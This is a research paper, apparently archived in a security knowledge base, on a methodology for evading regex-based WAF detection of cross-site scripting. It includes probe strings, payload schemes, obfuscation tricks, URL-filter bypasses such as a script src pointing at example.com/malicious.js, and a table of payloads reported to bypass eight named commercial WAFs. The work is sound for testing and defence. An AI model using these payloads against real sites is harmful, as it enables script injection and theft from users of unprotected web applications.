---
id: PAPERS-Bypassing_WAF_XSS_Detection_Me
title: Bypassing WAF XSS Detection Mechanisms
category: Research Papers
severity_range: Informational
source_file: (archived) papers/Bypassing WAF XSS Detection Mechanisms.pdf
---

# Bypassing WAF XSS Detection Mechanisms

> **Author:** Somdev Sangwan
> **Category:** Research Paper

## Abstract

This paper proposes a well-defined methodology to bypass Cross Site Scripting (XSS) security mechanisms by making assumptions about the rules being used to detect malicious strings by sending probes and crafting payloads based on the assumptions.

The proposed methodology consists of three phases: determining payload structure, probing and obfuscation. Determining various payload structures for a given context provides a precise idea of the optimal testing approach. The next phase, probing, involves testing various strings against the target's security mechanisms. The target's responses are analyzed in order to make assumptions based on the analysis. Finally, obfuscation and other tweaks are made to the payload if required.

The author assumes that the reader has at least basic level knowledge of Cross Site Scripting, Hypertext Markup Language (HTML) and JavaScript.

Throughout this paper, `{string}` represents components of a payload scheme and `{?string}` represents an optional component. It is advised to URL-encode URL-unsafe characters such as `+` and `&` before using them in payloads. While probing, a harmless string should be used instead of `{javascript}`.

## Introduction

Cross Site Scripting (XSS) is one of the most commonly found web application vulnerabilities. It can be completely prevented by sanitizing user input, escaping output based on the context, proper usage of Document Object Model (DOM) sinks and sources, enforcing proper Cross Origin Resource Sharing (CORS) policy and other security practices.

Despite these preventative techniques being public knowledge, Web Application Firewalls (WAF) or custom filters are widely used to add another layer of security to protect web applications from the exploitation of flaws introduced by human error or newly discovered attack vectors. While machine learning is still being experimented with by WAF vendors, regular expressions remain the most widely used means of detection of malicious strings. This paper proposes a methodology to construct XSS payloads that do not match the regular expressions being used by such security mechanisms.

## HTML Context

When the user input is reflected within the HTML code of a webpage, it is said to be in the HTML context. This context can further be divided into sub-contexts based on the location of the reflection.

- **Inside Tag** — `<input type="text" value="$input">`
- **Outside Tag** — `<span>You entered $input</span>`

### Outside Tag

The `primary character` for this context is `<` which is responsible for starting an HTML tag. According to the HTML specification, a tag name must start with an alphabet. With this information, the following probes can be used to determine the regular expression being used to match the tag name:

- `<svg>` — If passes, no tag checking is in place
- `<dev>` — If fails, `<[a-z]+`
- `x<dev>` — If passes, `^<[a-z]+`
- `<dEv>` — If fails, `<[a-zA-Z]+`
- `<d3V>` — If fails, `<[a-zA-Z0-9]+`
- `<d|3v>` — If fails, `<.+`

If none of these probes are allowed by the security mechanism, it cannot be bypassed. Such restrictive rules should be discouraged due to the high false positive rate.

If any of the above probes go unblocked, a number of payload schemes can be used to craft a payload.

#### Payload Scheme #1

```
<{tag}{filler}{event_handler}{?filler}={?filler}{javascript}{?filler}{>,//,Space,Tab,LF}>
```

Once an appropriate value of `{tag}` is found, the next step is to guess the regular expression being used for matching the filler between tag and event handler. This can be done with the following probes:

- `<tag xxx>` — If fails, `{space}`
- `<tag%09xxx>` — If fails, `[\s]`
- `<tag%09%09xxx>` — If fails, `\s+`
- `<tag/xxx>` — If fails, `[\s/]+`
- `<tag%0axxx>` — If fails, `[\s\n]+`
- `<tag%0dxxx>` — If fails, `[\s\n\r]+`
- `<tag/~/xxx>` — If fails, `.+`

The event handler is one of the most crucial parts of the payload structure. It is often matched by either a general regular expression of kind `on\w+` or a blacklist such as `on(load|click|error|show)`. The first regex is very restrictive and cannot be bypassed, while the blacklist pattern is often bypassed using lesser-known event handlers. The approach being used can be identified by two simple checks:

- `<tag{filler}onxxx>` — If fails, `on\w+`. If passes, `on(load|click|error|show)`
- `<tag{filler}onclick>` — If passes, no event handler checking is in place

If the regex turns out to be `on\w+`, it cannot be bypassed as all event handlers start with `on`. Move on to the next payload scheme. If it follows the blacklist approach, find event handlers that are not blacklisted.

Some event handlers commonly absent from WAF blacklists:

- `onauxclick`
- `ondblclick`
- `oncontextmenu`
- `onmouseleave`
- `ontouchcancel`

The testing of fillers adjacent to `=` should only be tested if `<tag{filler}{event_handler}=d3v` is being blocked by the security mechanism.

The JavaScript code itself is the active part of the payload, but making assumptions about regex used to match it is not required — JavaScript code is arbitrary and cannot be matched by a predefined pattern.

The payload can be closed in the following ways:

- `<payload>`
- `<payload{space}`
- `<payload//`
- `<payload%0a`
- `<payload%0d`
- `<payload%09`

Note that the HTML specification allows `<tag{white space}{anything here}>`, meaning an HTML tag with arbitrary content after the first whitespace is valid as long as a `>` appears somewhere later. This makes the above closing methods viable.

#### Payload Scheme #2

```
<sCriPt{filler}sRc{?filler}={?filler}{url}{?filler}{>,//,Space,Tab,LF}>
```

Testing for fillers and ending strings is similar to Payload Scheme #1. Note that `?` can be used at the end of the URL (if no filler is used after it) instead of ending the tag — every character after `?` will be treated as part of the URL until `>` is encountered.

Payloads using the `<object>` tag can be crafted similarly:

```
<obJecT{filler}data{?filler}={?filler}{url}{?filler}{>,//,Space,Tab,LF}>
```

#### Payload Scheme #3

This payload scheme has two variants: **plain** and **obfuscatable**.

The plain variant is often matched by patterns such as `href[\s]{0,}=[\s]{0,}javascript:`.

```
<A{filler}hReF{?filler}={?filler}JavaScript:{javascript}{?filler}{>,//,Space,Tab,LF}>
```

The obfuscatable variant uses character obfuscation to bypass regex detection:

```
<A{filler}hReF{?filler}={?filler}{quote}{special}:{javascript}{quote}{?filler}{>,//,Space,Tab,LF}>
```

Where `{special}` is an obfuscated version of `javascript` using newline and tab characters:

- `j%0aAv%0dasCr%09ipt:`
- `J%0aa%0av%0aa%0as%0ac%0ar%0ai%0ap%0aT%0a:`
- `J%0aa%0dv%09a%0as%0dc%09r%0ai%0dp%09T%0d%0a:`

Numeric character encoding (decimal and hexadecimal) can also be used:

- `&#74;avascript&colon;`
- `jav&#x61;&#115;cript:`

These obfuscation techniques can be combined:

- `&#74;ava%0a%0d%09script&colon;`

### Executable and Non-executable Context

Outside tag context can be further divided into **Executable** and **Non-executable** context based on whether the injected payload can execute without special aid.

Non-executable context occurs when input is reflected within an HTML comment (`<!--$input-->`) or inside one of these tags:

- `<style>`
- `<title>`
- `<noembed>`
- `<template>`
- `<noscript>`
- `<textarea>`

These tags must be closed before the payload executes. Closing tag probes:

- `</tag>`
- `</tAg/x>`
- `</tag{space}>`
- `</tag//>`
- `</tag%0a>`
- `</tag%0d>`
- `</tag%09>`

Once a working closing tag is found, `{closing_tag}{payload_from_executable_section}` can be used for a successful injection.

### Within/as Attribute Value

The `primary character` for this context is the quote used to enclose the attribute value. For instance, if input is reflected as `<input value="$input" type="text">`, the primary character would be `"`. However, in some cases, the primary character is not required to break out of context.

#### Inside an Event Handler

If the input is reflected within the value of an event handler, e.g., `<tag event_handler="function($input)">`, triggering the event handler will execute the JavaScript present in the value.

#### Inside `src` Attribute

If the input is reflected as the value of the `src` attribute of a `<script>` or `<iframe>` tag, a malicious script or webpage can be loaded directly:

```html
<script src="http://example.com/malicious.js">
```

Bypassing URL matching regular expressions:

- `//example.com/xss.js` bypasses `http(?s)://`
- `/////////example.com/xss.js` bypasses `(?:http(?s):?)?//`
- `/\///\\/example.com/xss.js` bypasses `(?:http(?s):?)?//+`

#### Inside `srcdoc` Attribute

If the input is reflected as the value of the `srcdoc` attribute of an `<iframe>`, an escaped HTML document can be supplied:

```html
<iframe srcdoc="&lt;svg/onload=alert()&gt;">
```

#### Generic Attributes

The most common type of attribute context reflection is:

```html
<input type="text" value=""/onfocus="alert()$input">
```

This can be divided into two categories based on interactivity.

##### Interactable

When the input is reflected within an interactable tag (clickable, hoverable, focusable), only a quote is needed to break out of context:

```
{quote}{filler}{event_handler}{?filler}={?filler}{javascript}
```

Check if the quote is being blocked by the WAF with: `x"y`

Event handlers that can be bound to any tag:

- `onclick`, `onauxclick`, `ondblclick`
- `ondrag`, `ondragend`, `ondragenter`, `ondragexit`, `ondragleave`, `ondragover`, `ondragstart`
- `onmousedown`, `onmouseenter`, `onmouseleave`, `onmousemove`, `onmouseout`, `onmouseover`, `onmouseup`

##### Intractable

When the input is reflected within a non-interactable tag, breaking out of the tag itself is required:

```
{quote}>{payload_from_html_context_section}
```

## JavaScript Context

### Inside String Variable

The most common JavaScript context reflection is within a string variable, e.g., `var name = '$input';`

#### Payload Scheme #1

```
{quote}{delimiter}{javascript}{delimiter}{quote}
```

Where the delimiter is typically a JavaScript operator such as `^`. Example payloads for a single-quoted string variable:

- `'^{javascript}^'`
- `'*{javascript}*'`
- `'+{javascript}+'`
- `'/{javascript}/'`
- `'%{javascript}%'`
- `'|{javascript}|'`
- `'<{javascript}<'`
- `'>{javascript}>'`

#### Payload Scheme #2

```
{quote}{delimiter}{javascript}//
```

Uses a single-line comment to comment out the rest of the line:

- `'<{javascript}//'`
- `'|{javascript}//'`
- `'^{javascript}//'`

### Within Code Blocks

Input often gets reflected into JavaScript code blocks. For example:

```javascript
function example(age, subscription) {
    if (subscription) {
        if (age > 18) {
            another_function('$input');
        }
    } else {
        console.log('Requirements not met.');
    }
}
```

If we have not paid for the subscription, we need to escape the `if (subscription)` block by closing condition blocks and function calls. The payload `');}}alert();if(true){('` transforms the code as follows:

```javascript
function example(age, subscription) {
    if (subscription) {
        if (age > 18) {
            another_function('');}}alert();if(true){('');
        }
    } else {
        console.log('Requirements not met.');
    }
}
```

Indented view:

```javascript
function example(age, subscription) {
    if (subscription) {
        if (age > 18) {
            another_function('');
        }
    }
    alert();
    if (true) {
        ('');
    }
    else {
        console.log('Requirements not met.');
    }
}
```

Breaking it down:
- `);` closes the current function call
- First `}` closes the `if (age > 18)` block
- Second `}` closes the `if (subscription)` block
- `alert();` is the test function
- `if(true){` starts a new block to keep syntax valid
- `('` combines with the remaining function call

This payload can also be obfuscated:

```
');%0a}%0d}%09alert();/*anything here*/if(true){//anything here%0a('
```

As a general escape hatch, `</scRipT{?filler}>{html_context_payload}` can break out of JavaScript context entirely. This should be tried first but is likely to be detected.

## Bypassing WAFs in the Wild

During this research, a total of eight WAFs were bypassed. Vendors were notified via responsible disclosure; some bypasses may have been patched.

| WAF | Payload | Bypass Technique |
|-----|---------|------------------|
| Cloudflare | `<a"/onclick=(confirm)()>click` | Non-whitespace filler |
| Wordfence | `<a/href=javascript&colon;alert()>click` | Numeric character encoding |
| Barracuda | `<a/href=&#74;ava%0a%0d%09script&colon;alert()>click` | Numeric character encoding |
| Akamai | `<d3v/onauxclick=[2].some(confirm)>click` | Missing event handler + function call obfuscation |
| Comodo | <code>&lt;d3v/onauxclick=(((confirm)))``&gt;click</code> | Missing event handler + function call obfuscation |
| F5 | `<d3v/onmouseleave=[2].some(confirm)>click` | Missing event handler + function call obfuscation |
| ModSecurity | `<details/open/ontoggle=alert()>` | Missing tag from blacklist |
| dotdefender | `<details/open/ontoggle=(confirm)()//` | Missing tag + function call obfuscation + alternate tag ending |

## References

- [HTML Specification](https://html.spec.whatwg.org/)
- [Numeric Character Reference](https://html.spec.whatwg.org/multipage/named-characters.html)
